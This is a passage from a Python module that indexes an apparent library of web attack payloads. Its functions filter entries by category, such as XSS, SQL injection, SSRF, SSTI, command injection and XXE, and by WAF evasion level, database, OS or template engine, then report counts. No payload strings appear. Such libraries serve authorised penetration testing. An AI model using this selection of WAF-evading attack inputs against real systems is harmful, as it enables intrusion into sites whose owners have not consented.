        category: xss, sqli, ssrf, ssti, cmdi, redirect, crlf, traversal,
                  nosql, xxe, smuggling, cache_deception
        waf_level: 0-3 (0=no evasion, 3=max evasion). Returns payloads <= this level.
        db: filter SQLi by database (mysql, postgres, mssql, oracle, generic)
        os_type: filter by OS (linux, windows, both)
        engine: filter SSTI by template engine

    Returns:
        List of payload dicts matching the criteria.
    """
    category_map = {
        "xss": XSS_ALL,
        "xss_reflected": XSS_REFLECTED,
        "xss_dom": XSS_DOM,
        "xss_stored": XSS_STORED,
        "xss_mxss": XSS_MXSS,
        "xss_blind": XSS_BLIND,
        "xss_waf": XSS_WAF_BYPASS,
        "sqli": SQLI_ALL,
        "sqli_error": SQLI_ERROR,
        "sqli_union": SQLI_UNION,
        "sqli_time": SQLI_TIME,
        "sqli_blind": SQLI_BLIND,
        "sqli_stacked": SQLI_STACKED,
        "sqli_second_order": SQLI_SECOND_ORDER,
        "sqli_waf": SQLI_WAF_BYPASS,
        "ssrf": SSRF_PAYLOADS,
        "ssti": SSTI_PAYLOADS,
        "cmdi": CMDI_PAYLOADS,
        "redirect": OPEN_REDIRECT_PAYLOADS,
        "crlf": CRLF_PAYLOADS,
        "traversal": PATH_TRAVERSAL_PAYLOADS,
        "nosql": NOSQL_PAYLOADS,
        "xxe": XXE_PAYLOADS,
        "smuggling": SMUGGLING_PAYLOADS,
        "cache_deception": CACHE_DECEPTION_PAYLOADS,
    }

    payloads = category_map.get(category, [])

    # Apply filters
    if waf_level is not None:
        payloads = [p for p in payloads if p.get("waf", 0) <= waf_level]

    if db:
        payloads = [p for p in payloads if p.get("db", "generic") in (db, "generic")]

    if os_type:
        payloads = [p for p in payloads if p.get("os", "both") in (os_type, "both")]

    if engine:
        payloads = [p for p in payloads if p.get("engine", "generic") in (engine, "generic")]

    return payloads


def get_payload_strings(category: str, **kwargs) -> list[str]:
    """Get just the payload strings (no metadata) for a category."""
    return [p["payload"] for p in get_payloads(category, **kwargs)]


def payload_stats() -> dict:
    """Return payload counts per category."""
    return {
        "xss_total": len(XSS_ALL),
        "xss_reflected": len(XSS_REFLECTED),
        "xss_dom": len(XSS_DOM),
        "xss_stored": len(XSS_STORED),
        "xss_mxss": len(XSS_MXSS),
        "xss_blind": len(XSS_BLIND),
        "xss_waf_bypass": len(XSS_WAF_BYPASS),
        "sqli_total": len(SQLI_ALL),
        "ssrf": len(SSRF_PAYLOADS),
        "ssti": len(SSTI_PAYLOADS),
        "cmdi": len(CMDI_PAYLOADS),
        "redirect": len(OPEN_REDIRECT_PAYLOADS),
        "crlf": len(CRLF_PAYLOADS),
        "traversal": len(PATH_TRAVERSAL_PAYLOADS),
        "nosql": len(NOSQL_PAYLOADS),
        "xxe": len(XXE_PAYLOADS),
        "smuggling": len(SMUGGLING_PAYLOADS),
        "cache_deception": len(CACHE_DECEPTION_PAYLOADS),
        "GRAND_TOTAL": (len(XSS_ALL) + len(SQLI_ALL) + len(SSRF_PAYLOADS) +
                        len(SSTI_PAYLOADS) + len(CMDI_PAYLOADS) + len(OPEN_REDIRECT_PAYLOADS) +
                        len(CRLF_PAYLOADS) + len(PATH_TRAVERSAL_PAYLOADS) + len(NOSQL_PAYLOADS) +
                        len(XXE_PAYLOADS) + len(SMUGGLING_PAYLOADS) + len(CACHE_DECEPTION_PAYLOADS)),
    }


if __name__ == "__main__":
    stats = payload_stats()
    for cat, count in stats.items():
        print(f"  {cat}: {count}")
